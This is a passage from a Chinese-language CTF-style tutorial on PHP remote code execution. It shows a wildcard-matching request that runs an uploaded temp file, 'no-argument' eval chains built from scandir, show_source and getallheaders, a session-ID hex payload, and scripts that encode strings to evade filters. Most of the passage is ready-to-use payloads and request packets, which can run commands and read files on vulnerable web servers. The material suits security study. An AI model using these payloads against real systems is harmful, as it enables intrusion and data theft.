    if r.text.find("flag") >0:
        print(r.text)
        break
```

我们通过发送一个上传文件的POST包，此时PHP会将我们上传的文件保存在临时文件夹下，默认的文件名是`/tmp/phpXXXXXX`，文件名最后6个字符是随机的大小写字母。由于字母数字被过滤，所以所有的字母数字都用?通配符代替

**关于正则部分**

```ruby
. /???/????????[@-[]
```

根据观察，文件的最后一位必定为大写字母，所以可以通过正则强制匹配大写字符增加成功几率，详见开头ascii码表

**关于.**

```bash
. filename
```

用当前的shell执行一个文件中的命令。当前运行的shell是bash，则. file的意思就是用bash执行filename文件中的命令。所以我们就可以用.来执行我们上传的恶意文件

参考请求包

```llvm
POST /?shell=?><?=`.+/%3f%3f%3f/%3f%3f%3f%3f%3f%3f%3f%3f[%40-[]`%3b?> HTTP/1.1
Host: 192.168.43.210:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:79.0) Gecko/20100101 Firefox/79.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Content-Type:multipart/form-data;boundary=--------123
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1
Content-Length: 109

----------123
Content-Disposition:form-data;name="file";filename="1.txt"

#!/bin/sh
ls /
----------123--
```

#### 有或无参数rce

所谓无参数rce就是利用各种已定义函数的复杂搭配，在eval命令执行的条件下成功构造我们所需的恶意代码的操作。例如下方简介表格中的最后一条代码串。

示例代码

```php
if(';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['code'])) {
    eval($_GET['code']);
}
```

##### 常见函数及简介

| 函数 | 效果 |
| --- | --- |
| include() | 包含文件内容 |
| require() | 包含文件内容 |
| include_once() | 包含文件内容 |
| require_once() | 包含文件内容 |
| foreach($a as $x => $y) | $a为数组,将数组名和值循环赋值给$x和$y |
| exit($a) | 输出$a并退出当前脚本 |
| show_source() | 显示文件内容 |
| file_get_contents() | 显示文件内容 |
| highlight_file() | 显示文件内容 |
| readfile() | 显示文件内容 |
| var_dump() | 打印数组，显示文件名 |
| printf() | 显示文件内容 |
| next() | 数组指针移动到下一位 |
| array_reverse() | 数组位置前后调转 |
| show_source(next(array_reverse(scandir(current(localeconv()))))) | 输出当前目录倒数第二个文件内容 |
| localeconv() | 详细的自己搜，返回一个数组，数组的第一个是小数点字符，因此可以用current()提取一个. |
| current()或pos() | 提取数组第一个元素的值 |
| scandir() | 显示目录中的所有文件 |
| scandir(current(localeconv())) | 查看目录 |
| var_dump(scandir(current(localeconv()))) | 输出目录 |
| array_flip() | 交换数组中的键和值，成功时返回交换后的数组 |
| array_rand() | 从数组中随机取出一个或多个单元 |
| end() | 取出数组中的最后一位 |
| chdir() | 目录跳转，例如chdir(‘…’)就是跳转到上级目录 |
| get_defined_vars() | 返回由所有已定义变量所组成的数组（全局变量） |
| dirname() | 返回当前文件的路径，就是pwd |
| getcwd() | 返回当前的工作目录 |
| getallheaders() | 返回所有的请求头数组 |
| getenv() | php7.1版本以后才能使用，获取环境变量 |
| time() | 返回当前的Unix时间戳 |
| localtime() | 取得本地时间 |
| localtime(time()) | 返回一个数组，0-60之间 |
| __halt_compiler(); | 停止对当前脚本的编译，可用于去掉后边没用的字符串 |
| pos() | 取出数组的第一个元素 |
| print_r(scandir(next(scandir(getcwd())))); | 输出上级目录 |
| print_r(highlight_file(array_rand(array_flip(scandir(current(localeconv())))))); | 赌狗操作，随机读当前目录文件 |

**查看当前目录文件**

```isbl
print_r(scandir(current(localeconv())));
```

**读取当前目录文件**

```isbl
show_source(end(scandir(getcwd())));
show_source(current(array_reverse(scandir(getcwd()))));
```

**随机返回当前目录文件**

```isbl
highlight_file(array_rand(array_flip(scandir(getcwd()))));
show_source(array_rand(array_flip(scandir(getcwd()))));
show_source(array_rand(array_flip(scandir(current(localeconv())))));
```

**查看上级目录**

```isbl
print_r(scandir(dirname(getcwd())));
print_r(scandir(next(scandir(getcwd()))));
print_r(scandir(next(scandir(getcwd()))));
```

**读取上级目录文件**

```isbl
show_source(array_rand(array_flip(scandir(dirname(chdir(dirname(getcwd())))))));
show_source(array_rand(array_flip(scandir(chr(ord(hebrevc(crypt(chdir(next(scandir(getcwd())))))))))));
show_source(array_rand(array_flip(scandir(chr(ord(hebrevc(crypt(chdir(next(scandir(chr(ord(hebrevc(crypt(phpversion())))))))))))))));
```

**查看根目录文件名**

```isbl
print_r(scandir(chr(ord(strrev(crypt(serialize(array())))))));
```

##### session_id

通过开启session，构造恶意session值进而执行任意恶意代码，构造脚本如下

```php
<?php
echo bin2hex("phpinfo();");
?>
```

恶意代码

```php
eval(hex2bin(session_id(session_start())));
```

恶意session值

```abnf
phpsessid=706870696e666f28293b
```

##### getallheaders

示例代码

源代码

```php
<?php
highlight_file(__FILE__);
// FLAG in the flag.php
$file = $_GET['file'];
if(isset($file) && !preg_match('/base|rot/i',$file)){
    @include($file);
}else{
    die("nope");
}
?>
```

**payload:**

```reasonml
eval(array_pop(getallheaders()));
//这里的array_pop是弹出http头的最后一个
//getallheaders()会获取所有请求头信息的一个数组
```

```perl
请求头:
因为得是在最后一个，所以用字母让他排到最后,例如：
ZZZZZ=phpinfo();

或者使用
eval(pos(next(array_reverse(getallheaders())));
```

![image-20240123225738166](./images/12.webp)

注意看，此时我们通过print成功输出了getallheaders的数组，并构造了恶意请求头ZZZZZZ，看图可得其位于最后一位

![image-20240123225838387](./images/13.webp)

此时我们可以通过end函数成功提取到了我们构造的ZZZZZ的值

![image-20240123225922913](./images/14.webp)

将print换成eval即可发现我们成功执行了phpinfo

##### get_defined_vars

```autoit
获取全局变量$_POST   $_GET    $_FILE    $_COOKIE
```

![image-20240123225218898](./images/15.webp)

由图可得，我们获取了所有的全局变量

![image-20240123225346696](./images/16.webp)

观察这张图，我利用了两个pos成功提取出了我们恶意构造的123这一变量

![image-20240123225447536](./images/17.webp)

此时我将print换成了system，再将恶意构造的123换成了系统命令ls，发包后即可发现我们成功执行了ls系统命令

#### 绕过简介

eval类和system类命令执行的绕过大同小异，此处额外提供两个仅在eval类生效的脚本，其本质为php的字符解析机制和php的函数利用，以下可用于绕过特殊字符段的过滤，适用于show_source等多种2.2.2中的显示和包含文件函数的参数构造

**1.16进制绕过"\x77\x61\x66\x2e\x70\x68\x70"，外面必须为双引号**

16进制的构造脚本

```isbl
original_string=''
while(original_string!='end'):
    original_string = input()
    hex_representation = "\\x".join("{:02x}".format(ord(char)) for char in original_string)
    final_result = "\\x" + hex_representation
    print(final_result)
```

**2.chr函数绕过chr(119).chr(97).chr(102).chr(46).chr(112).chr(104).chr(112)**

chr的构造脚本

```livecodeserver
def convert_to_ascii_special(text):
    ascii_special = ''
    for char in text:
        ascii_code = ord(char)
        ascii_special += 'chr({}).'.format(ascii_code)
    ascii_special = ascii_special[:-1]  # 去除最后一个加号
    return ascii_special

user_input=''
while(user_input!='end'):
    user_input = input("请输入要转换的字符：")
    result = convert_to_ascii_special(user_input)
    print(result)
```

**3.八进制绕过**

参考链接：

<https://blog.csdn.net/qq_56815564/article/details/130279662>

<https://www.leavesongs.com/PENETRATION/webshell-without-alphanum-advanced.html>

<https://blog.csdn.net/kali_Ma/article/details/122544274>
